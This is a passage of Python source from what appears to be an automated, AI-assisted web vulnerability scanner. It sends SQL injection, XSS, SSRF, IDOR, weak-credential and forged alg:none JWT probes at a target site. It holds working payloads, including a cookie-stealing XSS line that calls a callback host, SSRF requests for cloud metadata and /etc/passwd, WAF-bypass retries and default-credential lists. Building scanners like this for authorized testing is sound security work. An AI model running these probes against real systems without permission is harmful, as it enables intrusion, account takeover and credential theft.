            # Baseline request with normal values
            baseline_data = {}
            for f in fields:
                fname = f.get("name", "") if isinstance(f, dict) else str(f)
                ftype = f.get("type", "text") if isinstance(f, dict) else "text"
                if "email" in fname.lower():
                    baseline_data[fname] = "test@example.com"
                elif "pass" in fname.lower():
                    baseline_data[fname] = "TestPass123"
                else:
                    baseline_data[fname] = "testvalue"

            try:
                t0 = time.time()
                baseline_resp = await client.post(full_url, data=baseline_data, timeout=10)
                baseline_time = time.time() - t0
                baseline_size = len(baseline_resp.text)

                for payload, vuln_type in timing_payloads:
                    inject_data = {k: payload for k in baseline_data}
                    await _emit_attempt(scan_id, action, "POST", vuln_type, payload)

                    t0 = time.time()
                    inject_resp = await client.post(full_url, data=inject_data, timeout=15)
                    inject_time = time.time() - t0
                    inject_size = len(inject_resp.text)

                    time_diff = inject_time - baseline_time
                    anomaly = f"Timing anomaly: {time_diff:.1f}s delay" if time_diff > 2.0 else ""
                    # Only emit timing requests with anomalies
                    if anomaly:
                        await _emit_http_request(scan_id, "POST", action, inject_resp.status_code, inject_time * 1000, "Injection", anomaly)
                    size_diff_pct = abs(inject_size - baseline_size) / max(baseline_size, 1) * 100

                    test_results.append({
                        "endpoint": action, "method": "POST", "payload": payload,
                        "status": inject_resp.status_code,
                        "body_snippet": inject_resp.text[:500],
                        "differential": {
                            "baseline_time": round(baseline_time, 2),
                            "inject_time": round(inject_time, 2),
                            "time_diff": round(time_diff, 2),
                            "baseline_size": baseline_size,
                            "inject_size": inject_size,
                            "size_diff_pct": round(size_diff_pct, 1),
                        },
                    })

                    # Time-based blind SQLi: >2.5s differential
                    if time_diff > 2.5:
                        await state.add_vuln({
                            "vulnType": vuln_type,
                            "severity": "critical",
                            "endpoint": action,
                            "method": "POST",
                            "payload": payload,
                            "proof": f"Response delayed by {time_diff:.1f}s (baseline: {baseline_time:.1f}s, injected: {inject_time:.1f}s)",
                            "cwe": "CWE-89",
                        }, email)
                        break
            except Exception:
                continue

        # Also test API routes with GET params
        for route in attack_surface.api_routes:
            path = route.get("path", "")
            if not path:
                continue
            full_url = f"{target_url.rstrip('/')}{path}"

            for payload, vuln_type in payloads[:2]:  # Just first 2 for GET
                await _emit_attempt(scan_id, path, "GET", vuln_type, payload)
                try:
                    resp = await client.get(full_url, params={"id": payload, "q": payload}, timeout=10)
                    body = resp.text.lower()

                    test_results.append({
                        "endpoint": path, "method": "GET", "payload": payload,
                        "status": resp.status_code, "body_snippet": body[:500],
                        "content_type": resp.headers.get("content-type", ""),
                    })

                    if any(ind in body for ind in sql_indicators):
                        await state.add_vuln({
                            "vulnType": vuln_type,
                            "severity": "critical",
                            "endpoint": path,
                            "method": "GET",
                            "payload": payload,
                            "proof": f"HTTP {resp.status_code} — SQL error in response",
                            "cwe": "CWE-89",
                        }, email)
                        break
                except Exception:
                    continue

        # Fallback: When no forms found, test API endpoints with POST + JSON injection
        if not attack_surface.forms:
            api_endpoints = [ep for ep in attack_surface.endpoints
                            if re.match(r'^/(api|rest|v\d+)/', ep.get("path", ""))]
            # Also include any endpoint that returned JSON
            for ep in attack_surface.endpoints:
                if "application/json" in ep.get("contentType", "") and ep not in api_endpoints:
                    api_endpoints.append(ep)

            common_field_sets = [
                ["email", "password"],
                ["username", "password"],
                ["q"], ["search"], ["id"],
            ]

            for ep in api_endpoints[:20]:  # Cap at 20
                path = ep.get("path", "/")
                full_url = f"{target_url.rstrip('/')}{path}"

                for payload, vuln_type in payloads[:2]:
                    for field_set in common_field_sets[:3]:
                        json_data = {f: payload for f in field_set}
                        await _emit_attempt(scan_id, path, "POST", vuln_type, payload)
                        try:
                            t_start = time.time()
                            resp = await client.post(full_url, json=json_data, timeout=10)
                            t_dur = (time.time() - t_start) * 1000
                            body = resp.text.lower()
                            tests_run += 1

                            anomaly = ""
                            if any(ind in body for ind in sql_indicators):
                                anomaly = "SQL error in response"
                            elif resp.status_code >= 500:
                                anomaly = f"Server error {resp.status_code}"

                            if anomaly:
                                await _emit_http_request(scan_id, "POST", path, resp.status_code, t_dur, "Injection", anomaly)

                            test_results.append({
                                "endpoint": path, "method": "POST (JSON)", "payload": payload,
                                "status": resp.status_code, "body_snippet": body[:500],
                                "content_type": resp.headers.get("content-type", ""),
                                "fields_tested": field_set,
                            })

                            if any(ind in body for ind in sql_indicators):
                                await state.add_vuln({
                                    "vulnType": vuln_type,
                                    "severity": "critical",
                                    "endpoint": path,
                                    "method": "POST",
                                    "payload": f"{json.dumps(json_data)}",
                                    "proof": f"HTTP {resp.status_code} — SQL error indicator in JSON API response",
                                    "cwe": "CWE-89",
                                }, email)
                                break
                        except Exception:
                            continue

    # Claude AI analysis of all collected results
    await _claude_analyze(scan_id, "Injection", test_results, state, email)


async def _analyze_xss(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Test for XSS. Only confirm if payload appears unescaped in HTML context."""
    payloads = [
        # Classic
        '<script>alert(1)</script>',
        '"><img src=x onerror=alert(1)>',
        '<svg/onload=alert(1)>',
        "'-alert(1)-'",
        # Polyglot XSS
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%%0telerik%%0calert(1)//';alert(1)//\";alert(1)//-->]<svg/onload=alert()>",
        # Event handlers
        '" onfocus="alert(1)" autofocus="',
        '" onmouseover="alert(1)" style="position:fixed;width:100%;height:100%"',
        '<details open ontoggle=alert(1)>',
        '<body onload=alert(1)>',
        # Filter bypass
        '<img src=x onerror=alert`1`>',
        '<svg><animate onbegin=alert(1) attributeName=x>',
        '<math><mi//xlink:href="data:x,<script>alert(1)</script>">',
        # DOM XSS probes
        'javascript:alert(document.domain)',
        '<img src=x onerror=fetch(`https://phantom.callback/${document.cookie}`)>',
        # Encoded variants
        '&#60;script&#62;alert(1)&#60;/script&#62;',
        '%3Cscript%3Ealert(1)%3C/script%3E',
    ]

    test_results = []
    xss_tests_run = 0

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        tested = set()

        for ep in attack_surface.endpoints:
            path = ep.get("path", "/")
            if path in tested:
                continue
            tested.add(path)

            full_url = f"{target_url.rstrip('/')}{path}"

            for payload in payloads:
                await _emit_attempt(scan_id, path, "GET", "XSS", payload)
                try:
                    t_start = time.time()
                    # Test multiple common param names
                    xss_params = {"q": payload, "search": payload, "query": payload,
                                  "input": payload, "name": payload, "comment": payload,
                                  "message": payload, "text": payload, "value": payload}
                    resp = await client.get(full_url, params=xss_params, timeout=10)
                    t_dur = (time.time() - t_start) * 1000
                    # WAF Bypass: retry on 403
                    if resp.status_code == 403:
                        bypass_resp = await _waf_bypass(scan_id, client, path, full_url, "GET", payload, "XSS", state)
                        if bypass_resp:
                            resp = bypass_resp
                            t_dur = 0
                    ct = resp.headers.get("content-type", "")

                    anomaly = "Payload reflected!" if payload in resp.text and "text/html" in ct else ""
                    xss_tests_run += 1
                    # Only emit http_request for anomalies or every 10th request
                    if anomaly or xss_tests_run % 10 == 1:
                        await _emit_http_request(scan_id, "GET", path, resp.status_code, t_dur, "XSS", anomaly)
                    if xss_tests_run % 8 == 0:
                        await emit_scan_event(scan_id, "analyzer_progress", {
                            "analyzer": "XSS",
                            "testsRun": xss_tests_run,
                            "vulnsFound": len(state.confirmed_vulns),
                        }, time.time() * 1000)

                    test_results.append({
                        "endpoint": path, "method": "GET", "payload": payload,
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                        "content_type": ct,
                        "payload_reflected": payload in resp.text,
                    })

                    if "text/html" in ct and payload in resp.text:
                        await state.add_vuln({
                            "vulnType": "Reflected XSS",
                            "severity": "high",
                            "endpoint": path,
                            "method": "GET",
                            "payload": payload,
                            "proof": f"Payload reflected unescaped in HTML response (HTTP {resp.status_code})",
                            "cwe": "CWE-79",
                        }, email)
                        break
                except Exception:
                    continue

        # XSS encoding differential — compare raw vs encoded reflection
        encoding_tests = [
            ('<img src=x onerror=alert(1)>', '&lt;img src=x onerror=alert(1)&gt;'),
        ]
        for raw_payload, encoded_payload in encoding_tests:
            for ep in list(tested)[:10]:  # Test up to 10 already-discovered endpoints
                full_url = f"{target_url.rstrip('/')}{ep}"
                try:
                    raw_resp = await client.get(full_url, params={"q": raw_payload}, timeout=10)
                    enc_resp = await client.get(full_url, params={"q": encoded_payload}, timeout=10)

                    raw_reflected = raw_payload in raw_resp.text
                    enc_reflected = encoded_payload in enc_resp.text

                    if raw_reflected and not enc_reflected:
                        test_results.append({
                            "endpoint": ep, "method": "GET",
                            "payload": raw_payload,
                            "status": raw_resp.status_code,
                            "body_snippet": raw_resp.text[:500],
                            "encoding_differential": True,
                            "raw_reflected": True,
                            "encoded_reflected": False,
                        })
                except Exception:
                    continue

        # Test forms too
        for form in attack_surface.forms:
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action or not fields:
                continue

            full_url = action if action.startswith("http") else f"{target_url.rstrip('/')}{action}"
            method = form.get("method", "POST").upper()

            for payload in payloads[:2]:
                await _emit_attempt(scan_id, action, method, "Stored XSS", payload)
                form_data = {(f.get("name") if isinstance(f, dict) else str(f)): payload for f in fields}
                try:
                    if method == "POST":
                        resp = await client.post(full_url, data=form_data, timeout=10)
                    else:
                        resp = await client.get(full_url, params=form_data, timeout=10)

                    test_results.append({
                        "endpoint": action, "method": method, "payload": payload,
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                        "content_type": resp.headers.get("content-type", ""),
                        "payload_reflected": payload in resp.text,
                    })

                    if "text/html" in resp.headers.get("content-type", "") and payload in resp.text:
                        await state.add_vuln({
                            "vulnType": "XSS via Form",
                            "severity": "high",
                            "endpoint": action,
                            "method": method,
                            "payload": payload,
                            "proof": f"Payload reflected unescaped after form submission",
                            "cwe": "CWE-79",
                        }, email)
                        break
                except Exception:
                    continue

        # Test API endpoints with XSS in JSON body (stored XSS via API)
        api_endpoints = [ep for ep in attack_surface.endpoints
                        if re.match(r'^/(api|rest|v\d+)/', ep.get("path", ""))]
        for ep in api_endpoints[:15]:
            path = ep.get("path", "/")
            full_url = f"{target_url.rstrip('/')}{path}"
            xss_payload = payloads[0]  # <script>alert(1)</script>

            # Try POST with XSS in common fields
            for field_name in ["comment", "review", "message", "feedback", "name", "body", "text"]:
                try:
                    resp = await client.post(full_url, json={field_name: xss_payload}, timeout=10)
                    xss_tests_run += 1

                    test_results.append({
                        "endpoint": path, "method": "POST (JSON)", "payload": xss_payload,
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                        "content_type": resp.headers.get("content-type", ""),
                        "field": field_name,
                        "payload_reflected": xss_payload in resp.text,
                    })

                    if xss_payload in resp.text:
                        await state.add_vuln({
                            "vulnType": "Stored XSS via API",
                            "severity": "high",
                            "endpoint": path,
                            "method": "POST",
                            "payload": f'{{"{ field_name}": "{xss_payload}"}}',
                            "proof": f"XSS payload stored and reflected via API (HTTP {resp.status_code})",
                            "cwe": "CWE-79",
                        }, email)
                        break
                except Exception:
                    continue

    # Claude AI analysis
    await _claude_analyze(scan_id, "XSS", test_results, state, email)


async def _analyze_auth(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Test authentication endpoints for weak creds and missing protections."""
    test_results = []

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:

        for flow in attack_surface.auth_flows:
            endpoint = flow.get("endpoint", "")
            if not endpoint:
                continue
            full_url = endpoint if endpoint.startswith("http") else f"{target_url.rstrip('/')}{endpoint}"
            fields = flow.get("fields", [])

            # Test weak creds — common defaults + Juice Shop style
            weak_creds = [
                {"email": "admin@admin.com", "password": "admin123"},
                {"email": "admin", "password": "admin"},
                {"email": "test@test.com", "password": "test"},
                {"email": "admin@example.com", "password": "password"},
                {"email": "admin@juice-sh.op", "password": "admin123"},
                {"email": "admin@juice-sh.op", "password": "admin1"},
                {"email": "jim@juice-sh.op", "password": "ncc-1701"},
                {"email": "user@example.com", "password": "password123"},
                {"email": "admin", "password": "admin123"},
                {"email": "root", "password": "root"},
                {"email": "administrator", "password": "administrator"},
            ]

            for creds in weak_creds:
                await _emit_attempt(scan_id, endpoint, "POST", "Weak Credentials", json.dumps(creds))
                try:
                    # Try both form-encoded and JSON
                    for content_fn in [
                        lambda: client.post(full_url, data=creds, timeout=10),
                        lambda: client.post(full_url, json=creds, timeout=10),
                    ]:
                        t_start = time.time()
                        resp = await content_fn()
                        t_dur = (time.time() - t_start) * 1000
                        # WAF Bypass: retry on 403
                        if resp.status_code == 403:
                            bypass_resp = await _waf_bypass(scan_id, client, endpoint, full_url, "POST", json.dumps(creds), "Auth", state)
                            if bypass_resp:
                                resp = bypass_resp
                                t_dur = 0
                        try:
                            resp_data = resp.json()
                        except Exception:
                            resp_data = {}

                        test_results.append({
                            "endpoint": endpoint, "method": "POST",
                            "payload": json.dumps(creds),
                            "status": resp.status_code,
                            "body_snippet": resp.text[:500],
                            "has_token": bool(resp_data.get("token") or resp_data.get("access_token")),
                            "redirect": resp.headers.get("location", ""),
                        })

                        has_token = bool(resp_data.get("token") or resp_data.get("access_token"))
                        anomaly = "Auth token returned!" if has_token else ""
                        # Only emit for anomalies or first attempt per endpoint
                        if anomaly or resp.status_code == 200:
                            await _emit_http_request(scan_id, "POST", endpoint, resp.status_code, t_dur, "Auth", anomaly)

                        # Look for success indicators
                        success = False
                        if resp.status_code == 200 and resp_data:
                            if any(resp_data.get(k) for k in ["token", "access_token", "jwt",
                                                                "session", "authentication", "user"]):
                                success = True
                            # Check for redirect to dashboard/home
                        if resp.status_code in (301, 302, 303) and resp.headers.get("location"):
                            loc = resp.headers.get("location", "").lower()
                            if any(w in loc for w in ["dashboard", "home", "profile", "admin"]):
                                success = True

                        if success:
                            await state.add_vuln({
                                "vulnType": "Weak Credentials",
                                "severity": "high",
                                "endpoint": endpoint,
                                "method": "POST",
                                "payload": json.dumps(creds),
                                "proof": f"Authentication succeeded with {creds.get('email')}:{creds.get('password')} (HTTP {resp.status_code})",
                                "cwe": "CWE-521",
                            }, email)
                            # Intel Board: share credentials
                            await state.post_intel("Auth", "credentials", {
                                "email": creds.get("email"), "password": creds.get("password"), "endpoint": endpoint
                            }, scan_id)
                            await _emit_agent_message(scan_id, "Auth Analyzer", "IDOR Analyzer",
                                f"Weak creds found ({creds.get('email')}) — try privileged access with these credentials.",
                                "finding")
                            # Cross-agent delegation: tell Injection to test authenticated endpoints
                            await state.delegate_task("Auth", "Injection",
                                "Test SQL injection on authenticated endpoints using discovered credentials",
                                {"credentials": creds, "endpoint": endpoint}, scan_id)
                            break
                except Exception:
                    continue

            # Test rate limiting
            await _emit_attempt(scan_id, endpoint, "POST", "Rate Limiting", "10 rapid requests")
            try:
                for _ in range(10):
                    await client.post(full_url, data={"email": "ratelimit@test.com", "password": "wrong"}, timeout=5)
                resp = await client.post(full_url, data={"email": "ratelimit@test.com", "password": "wrong"}, timeout=5)

                test_results.append({
                    "endpoint": endpoint, "method": "POST",
                    "payload": "11 rapid login attempts",
                    "status": resp.status_code,
                    "body_snippet": resp.text[:300],
                    "test_type": "rate_limiting",
                })

                if resp.status_code not in (429, 403):
                    await state.add_vuln({
                        "vulnType": "Missing Rate Limiting",
                        "severity": "medium",
                        "endpoint": endpoint,
                        "method": "POST",
                        "payload": "11 rapid login attempts with wrong password",
                        "proof": f"No rate limiting detected after 11 rapid requests (HTTP {resp.status_code})",
                        "cwe": "CWE-307",
                    }, email)
            except Exception:
                pass

        # Test JWT algorithm confusion (alg:none bypass)
        import base64 as _b64
        def _forge_jwt(payload_dict):
            h = _b64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b"=").decode()
            p = _b64.urlsafe_b64encode(json.dumps(payload_dict).encode()).rstrip(b"=").decode()
            return f"{h}.{p}."

        admin_paths = [ep.get("path", "") for ep in attack_surface.endpoints
                       if any(kw in ep.get("path", "").lower() for kw in ["admin", "panel", "dashboard", "management"])]
        # Also try common admin paths
        admin_paths += ["/administration", "/admin", "/api/admin", "/rest/admin"]

        for admin_path in set(admin_paths):
            fake_token = _forge_jwt({"sub": "admin@admin.com", "role": "admin", "iat": int(time.time())})
            full_url = f"{target_url.rstrip('/')}{admin_path}"
            await _emit_attempt(scan_id, admin_path, "GET", "JWT Bypass", "alg:none token")
            try:
                resp = await client.get(full_url, headers={"Authorization": f"Bearer {fake_token}"}, timeout=10)
                test_results.append({
                    "endpoint": admin_path, "method": "GET",
                    "payload": f"JWT alg:none (Bearer {fake_token[:50]}...)",
                    "status": resp.status_code,
                    "body_snippet": resp.text[:500],
                    "test_type": "jwt_bypass",
                })
                if resp.status_code == 200:
                    try:
                        data = resp.json()
                        if data and isinstance(data, (dict, list)):
                            await state.add_vuln({
                                "vulnType": "JWT Algorithm Confusion",
                                "severity": "critical",
                                "endpoint": admin_path,
                                "method": "GET",
                                "payload": f"alg:none JWT token",
                                "proof": f"Admin endpoint accessible with forged JWT (alg:none). HTTP {resp.status_code}",
                                "cwe": "CWE-287",
                            }, email)
                    except Exception:
                        pass
            except Exception:
                continue

    # Claude AI analysis
    await _claude_analyze(scan_id, "Auth", test_results, state, email)


async def _analyze_ssrf(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Test for SSRF on endpoints that might accept URLs."""
    payloads = [
        # AWS metadata
        ("http://169.254.169.254/latest/meta-data/", ["ami-id", "instance-id", "meta-data"], {}),
        # GCP metadata
        ("http://metadata.google.internal/computeMetadata/v1/", ["project-id", "instance", "attributes"],
         {"Metadata-Flavor": "Google"}),
        # Azure metadata
        ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", ["compute", "vmId", "subscriptionId"],
         {"Metadata": "true"}),
        # Local access
        ("http://127.0.0.1:22", ["ssh-", "openssh"], {}),
        ("file:///etc/passwd", ["root:x:0", "root:*:0"], {}),
        # IPv6 bypasses — need specific indicators, not generic HTML tags
        ("http://[::1]:80/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        ("http://[::ffff:127.0.0.1]/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        # URL parser confusion
        ("http://0x7f000001/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        ("http://0177.0.0.1/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        ("http://2130706433/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        # Redirect-based SSRF
        ("http://httpbin.org/redirect-to?url=http://169.254.169.254/latest/meta-data/",
         ["ami-id", "instance-id", "meta-data"], {}),
        # DNS rebinding
        ("http://7f000001.nip.io/", ["server at", "apache", "nginx"], {}),
        # Kubernetes internal
        ("http://kubernetes.default.svc/", ["kind", "apiVersion"], {}),
        # Docker internal
        ("http://172.17.0.1/", ["server at", "apache", "nginx"], {}),
        # Alternate cloud metadata
        ("http://169.254.169.254/latest/api/token", ["token", "ttl"], {"X-aws-ec2-metadata-token-ttl-seconds": "21600"}),
        # SSRF via DNS resolution
        ("http://localtest.me/", ["server at", "apache", "nginx"], {}),
    ]

    # Only test endpoints/params likely to accept URLs
    url_params = ["url", "link", "href", "src", "redirect", "next", "target", "callback", "return", "goto", "dest"]
    test_results = []

    async with httpx.AsyncClient(follow_redirects=False, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:

        for ep in attack_surface.endpoints:
            path = ep.get("path", "/")
            params = ep.get("params", [])
            method = ep.get("method", "GET").upper()
            full_url = f"{target_url.rstrip('/')}{path}"

            # Check if any param name suggests URL input
            has_url_param = any(p.lower() in url_params for p in params) if params else False
            path_suggests_url = any(w in path.lower() for w in ["proxy", "fetch", "redirect", "url", "link", "callback"])

            if not has_url_param and not path_suggests_url:
                continue

            for payload, indicators, extra_headers in payloads:
                await _emit_attempt(scan_id, path, method, "SSRF", payload)
                try:
                    req_headers = {"User-Agent": "Mozilla/5.0 Phantom/1.0"}
                    req_headers.update(extra_headers)
                    if method == "POST":
                        resp = await client.post(full_url, json={"url": payload}, headers=req_headers, timeout=10)
                    else:
                        resp = await client.get(full_url, params={"url": payload}, headers=req_headers, timeout=10)

                    # WAF Bypass: retry on 403
                    if resp.status_code == 403:
                        bypass_resp = await _waf_bypass(scan_id, client, path, full_url, method, payload, "SSRF", state)
                        if bypass_resp:
                            resp = bypass_resp
                    body = resp.text.lower()

                    test_results.append({
                        "endpoint": path, "method": method, "payload": payload,
                        "status": resp.status_code, "body_snippet": body[:500],
                        "redirect": resp.headers.get("location", ""),
                        "extra_headers": extra_headers if extra_headers else None,
                    })

                    # Skip error responses — 404/405/500 are NOT successful SSRF
                    if resp.status_code in (403, 404, 405, 500, 502, 503):
                        continue

                    # Emit only 200/201 SSRF responses — these are the interesting ones
                    if resp.status_code in (200, 201):
                        ssrf_anomaly = "SSRF response!" if any(ind in body for ind in indicators) else ""
                        await _emit_http_request(scan_id, method, path, resp.status_code, 0, "SSRF", ssrf_anomaly)

                    if any(ind in body for ind in indicators):
                        ssrf_type = "SSRF"
                        if "metadata" in payload.lower() or "169.254.169.254" in payload:
                            ssrf_type = "SSRF (Cloud Metadata)"
                        elif "redirect" in payload.lower():
                            ssrf_type = "SSRF (Redirect-based)"
                        elif any(x in payload for x in ["0x7f", "0177", "2130706433", "[::1]", "[::ffff"]):
                            ssrf_type = "SSRF (IP Bypass)"
                        await state.add_vuln({
                            "vulnType": ssrf_type,
                            "severity": "critical",
                            "endpoint": path,
                            "method": method,
                            "payload": payload,
                            "proof": f"Internal resource data leaked in response (HTTP {resp.status_code})",
                            "cwe": "CWE-918",
                        }, email)
                        # Intel Board: share discovered internal endpoint
                        await state.post_intel("SSRF", "internal_endpoint", {"url": payload, "via_endpoint": path}, scan_id)
                        break
                except Exception:
                    continue

    # Claude AI analysis
    await _claude_analyze(scan_id, "SSRF", test_results, state, email)


async def _analyze_idor(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Test for IDOR by accessing resources with sequential IDs."""
    test_results = []

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:

        for ep in attack_surface.endpoints:
            path = ep.get("path", "/")

            # Look for patterns like /users/1, /api/items/123, etc.
            if not re.search(r'/\d+', path):
                continue

            # Try adjacent IDs
            for test_id in [1, 2, 0, 999]:
                test_path = re.sub(r'/\d+', f'/{test_id}', path)
                full_url = f"{target_url.rstrip('/')}{test_path}"

                await _emit_attempt(scan_id, test_path, "GET", "IDOR", f"ID={test_id}")
                try:
                    resp = await client.get(full_url, timeout=10)
                    # WAF Bypass: retry on 403
                    if resp.status_code == 403:
                        bypass_resp = await _waf_bypass(scan_id, client, test_path, full_url, "GET", f"ID={test_id}", "IDOR", state)
                        if bypass_resp:
                            resp = bypass_resp

                    test_results.append({
                        "endpoint": test_path, "method": "GET",
                        "payload": f"ID={test_id}",
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                    })

                    if resp.status_code == 200:
                        try:
                            data = resp.json()
                            if data and isinstance(data, dict):
                                sensitive_fields = ["email", "username", "phone", "address",
                                                     "password", "token", "secret", "ssn", "credit"]
                                found = [k for k in data.keys() if any(s in k.lower() for s in sensitive_fields)]
                                if found:
                                    await state.add_vuln({
                                        "vulnType": "IDOR",
                                        "severity": "high",
                                        "endpoint": re.sub(r'/\d+', '/{id}', path),
                                        "method": "GET",
                                        "payload": f"Sequential ID access: {test_path}",
                                        "proof": f"Sensitive data ({', '.join(found)}) accessible with arbitrary ID (HTTP 200)",
                                        "cwe": "CWE-639",
                                    }, email)
                                    # Intel Board: share leaked data fields
                                    await state.post_intel("IDOR", "leaked_data", {"fields": found, "endpoint": test_path}, scan_id)
                                    return  # One IDOR finding is enough
                        except Exception:
                            pass
                except Exception:
                    continue

        # Also try API routes with ID params
        for route in attack_surface.api_routes:
            path = route.get("path", "")
            if not path or re.search(r'/\d+', path):
                continue  # Already tested above

            # Try appending IDs
            for test_id in [1, 2]:
                test_path = f"{path.rstrip('/')}/{test_id}"
                full_url = f"{target_url.rstrip('/')}{test_path}"

                await _emit_attempt(scan_id, test_path, "GET", "IDOR", f"Appended ID={test_id}")
                try:
                    resp = await client.get(full_url, timeout=10)

                    test_results.append({
                        "endpoint": test_path, "method": "GET",
                        "payload": f"Appended ID={test_id}",
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                    })

                    if resp.status_code == 200:
                        try:
                            data = resp.json()
                            if data and isinstance(data, (dict, list)):
                                if isinstance(data, dict):
                                    sensitive_fields = ["email", "username", "phone", "password", "token"]
                                    found = [k for k in data.keys() if any(s in k.lower() for s in sensitive_fields)]
                                    if found:
                                        await state.add_vuln({
                                            "vulnType": "IDOR",
                                            "severity": "high",
                                            "endpoint": f"{path}/{{id}}",
                                            "method": "GET",
                                            "payload": f"Accessing {test_path} without auth",
                                            "proof": f"Data with sensitive fields ({', '.join(found)}) accessible (HTTP 200)",
                                            "cwe": "CWE-639",
                                        }, email)
                                        return
                        except Exception:
                            pass
                except Exception:
                    continue

        # Actively probe common REST collection endpoints for data leakage
        # This catches cases where the recon didn't find resources with IDs
        rest_collections = set()
        for ep in attack_surface.endpoints:
            path = ep.get("path", "")
            # Extract collection base: /api/Users/1 -> /api/Users
            match = re.match(r'^(/(api|rest|v\d+)/\w+)', path)
            if match:
                rest_collections.add(match.group(1))

        for collection in rest_collections:
            # Try to list the entire collection (data leakage)
            full_url = f"{target_url.rstrip('/')}{collection}"
            await _emit_attempt(scan_id, collection, "GET", "IDOR", "Collection listing")
            try:
                resp = await client.get(full_url, timeout=10)
                if resp.status_code == 200:
                    try:
                        data = resp.json()
                        # If it returns a list of objects, check for sensitive data
                        items = data if isinstance(data, list) else data.get("data", data.get("items", data.get("results", [])))
                        if isinstance(items, list) and len(items) > 1:
                            # Check first item for sensitive fields
                            first = items[0] if items else {}
                            if isinstance(first, dict):
                                sensitive = ["email", "username", "phone", "password", "token",
                                           "secret", "ssn", "credit", "address", "card"]
                                found = [k for k in first.keys() if any(s in k.lower() for s in sensitive)]
                                test_results.append({
                                    "endpoint": collection, "method": "GET",
                                    "payload": "Collection listing without auth",
                                    "status": resp.status_code,
                                    "body_snippet": resp.text[:500],
                                    "record_count": len(items),
                                    "sensitive_fields": found,
                                })
                                if found:
                                    await state.add_vuln({
                                        "vulnType": "IDOR — Unauthenticated Data Access",
                                        "severity": "high",
                                        "endpoint": collection,
                                        "method": "GET",
                                        "payload": f"GET {collection} — no auth required",
                                        "proof": f"Collection exposes {len(items)} records with sensitive fields: {', '.join(found)}",
                                        "cwe": "CWE-639",
                                    }, email)
                    except Exception:
                        pass
            except Exception:
                continue

    # Claude AI analysis
    await _claude_analyze(scan_id, "IDOR", test_results, state, email)


async def _analyze_architecture(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Use Claude Sonnet to reason about architectural authorization vulnerabilities."""
    await _emit_agent_message(scan_id, "Architecture Analyzer", "Recon",
        "Analyzing application architecture for authorization vulnerabilities.", "request")

    # Build surface summary (capped sizes to fit context)
    surface_summary = {
        "endpoints": [{"path": ep.get("path"), "method": ep.get("method"), "statusCode": ep.get("statusCode"),
                       "authRequired": ep.get("authRequired"), "source": ep.get("source")}
                      for ep in attack_surface.endpoints[:50]],
        "forms": attack_surface.forms[:20],
        "auth_flows": attack_surface.auth_flows,
        "api_routes": [{"method": r.get("method"), "path": r.get("path")} for r in attack_surface.api_routes[:30]],
        "tech_stack": attack_surface.tech_stack,
        "subdomains": [s.get("subdomain") if isinstance(s, dict) else s for s in attack_surface.subdomains[:10]],
    }

    system = """You are an expert application security architect performing black-box authorization analysis.
Given the attack surface of a web application, identify potential architectural authorization vulnerabilities.

Analyze for these 6 patterns:
1. **IDOR patterns** — endpoints with IDs like /api/users/123, /orders/456
2. **Subscription tier bypass** — premium/billing/pro API routes that may lack enforcement
3. **Team/org boundary violations** — /api/team/{id}/ patterns where cross-tenant access may be possible
4. **Workflow state bypass** — checkout/verify/setup multi-step flows where steps can be skipped
5. **Role confusion** — admin endpoints returning non-403 to unauthenticated requests
6. **API version discrepancies** — /api/v1/ vs /api/v2/ where older versions may lack controls

For each finding, assign a confidence score:
- LOW (30-49%): pattern suggests possible vuln but common in secure apps too
- MEDIUM (50-74%): strong structural indicators, likely exploitable
- HIGH (75-95%): very strong indicators, high probability of exploitation

Return ONLY a JSON array. Each object must have:
- vulnType: string (prefix with "Hypothesized: ", e.g. "Hypothesized: IDOR")
- severity: "low" | "medium" | "high" (capped by confidence: low confidence → low severity max, medium → medium cap, high → natural severity)
- endpoint: string (the specific endpoint or pattern)
- method: "GET" | "POST"
- payload: string (what an attacker would try)
- proof: string (why this pattern is suspicious — cite specific endpoints/routes)
- confidence: number (30-95)
- cwe: string

If no patterns found, return []. Be analytical, not speculative."""

    prompt = f"Analyze this attack surface for architectural authorization vulnerabilities:\n\n{json.dumps(surface_summary, indent=2, default=str)[:10000]}"

    try:
        raw = await asyncio.to_thread(call_sonnet, prompt, system)
        vulns = _extract_json_array(raw)
        if not vulns or not isinstance(vulns, list):
            return

        for v in vulns:
            if not isinstance(v, dict):
                continue
            if not v.get("vulnType") or not v.get("endpoint"):
                continue

            confidence = v.get("confidence", 50)
            # Cap severity by confidence
            raw_severity = v.get("severity", "low")
            if confidence < 50:
                capped_severity = "low"
            elif confidence < 75:
                capped_severity = "medium" if raw_severity in ("medium", "high", "critical") else raw_severity
            else:
                capped_severity = raw_severity

            await state.add_vuln({
                "vulnType": v.get("vulnType", "Hypothesized Vulnerability"),
                "severity": capped_severity,
                "endpoint": v.get("endpoint", ""),
                "method": v.get("method", "GET"),
                "payload": v.get("payload", ""),
